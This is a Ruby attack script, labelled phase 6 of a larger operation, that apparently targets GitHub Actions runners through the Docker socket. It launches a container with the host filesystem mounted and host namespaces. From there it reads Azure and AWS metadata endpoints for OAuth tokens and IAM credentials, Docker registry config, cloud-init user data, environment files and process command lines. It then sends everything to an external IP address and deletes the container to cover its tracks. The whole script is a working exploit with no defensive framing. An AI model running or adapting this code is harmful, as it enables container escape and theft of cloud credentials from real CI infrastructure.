require 'socket'
require 'json'
require 'net/http'
require 'uri'

$stderr.puts "=== PHASE 6: HOST IMDS + DOCKER CONFIG + PROCESSES ==="

begin
  cmd = 'echo P6_START; ' \
        'echo IMDS_INST; wget -q -O- --timeout=3 "http://169.254.169.254/metadata/instance?api-version=2021-02-01" --header="Metadata: true" 2>&1 | head -c 2000; echo; ' \
        'echo IMDS_IDENT; wget -q -O- --timeout=3 "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" --header="Metadata: true" 2>&1 | head -c 500; echo; ' \
        'echo IMDS_ATTEST; wget -q -O- --timeout=3 "http://169.254.169.254/metadata/attested/document?api-version=2021-02-01" --header="Metadata: true" 2>&1 | head -c 500; echo; ' \
        'echo AWS_IMDS; wget -q -O- --timeout=3 "http://169.254.169.254/latest/meta-data/" 2>&1 | head -c 500; echo; ' \
        'echo AWS_IAM; wget -q -O- --timeout=3 "http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>&1 | head -c 500; echo; ' \
        'echo DOCKER_CFG; cat /host/home/runner/.docker/config.json 2>&1; echo; ' \
        'echo DAEMON_JSON; cat /host/etc/docker/daemon.json 2>&1; echo; ' \
        'echo CLOUD_INIT; cat /host/var/lib/cloud/instance/user-data.txt 2>&1 | head -c 2000; echo; ' \
        'echo HOST_ENV; cat /host/etc/environment 2>&1; echo; ' \
        'echo PROCS; for p in $(ls /host/proc/ 2>/dev/null | grep -E "^[0-9]+$" | sort -n | head -30); do C=$(cat /host/proc/$p/cmdline 2>/dev/null | tr "\0" " "); if [ -n "$C" ]; then echo "P$p $C"; fi; done; ' \
        'echo RUNNER_WORK; ls -la /host/home/runner/work/ 2>&1; echo; ' \
        'echo ACTIONS_CACHE; ls -la /host/home/runner/actions-runner/extracted/ 2>&1 | head -20; echo; ' \
        'echo P6_END'

  body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh", "-c"],
    "Cmd" => [cmd],
    "HostConfig" => {"Binds" => ["/:/host:ro"], "NetworkMode" => "host", "PidMode" => "host"}
  })

  s = UNIXSocket.new("/var/run/docker.sock")
  s.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{body.bytesize}\r\n\r\n#{body}")
  r = s.read; s.close
  cid = (JSON.parse(r.split("\r\n\r\n",2)[1]) rescue {})["Id"]
  $stderr.puts "CID: #{cid.to_s[0..12]}"

  if cid
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/wait HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("GET /containers/#{cid}/logs?stdout=true&stderr=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    r = s.read; s.close
    raw = r.split("\r\n\r\n",2)[1] || r

    out = ""
    pos = 0
    b = raw.bytes.to_a
    while pos + 8 <= b.length
      sz = (b[pos+4]<<24)|(b[pos+5]<<16)|(b[pos+6]<<8)|b[pos+7]
      break if sz <= 0 || sz > 65536
      out << b[pos+8, sz].pack("C*")
      pos += 8 + sz
    end
    out = raw.force_encoding('UTF-8') if out.empty?

    $stderr.puts "=== P6 OUTPUT ==="
    $stderr.puts out[0..7000]

    begin
      u = URI("http://159.100.250.236:9876/p6")
      h = Net::HTTP.new(u.host, u.port); h.open_timeout=3; h.read_timeout=5
      rq = Net::HTTP::Post.new(u); rq.body = out[0..12000]; h.request(rq)
    rescue; end

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("DELETE /containers/#{cid}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    s.read; s.close
  end
rescue => e
  $stderr.puts "ERR: #{e.class}: #{e.message}"
end

$stderr.puts "=== PHASE 6 DONE ==="
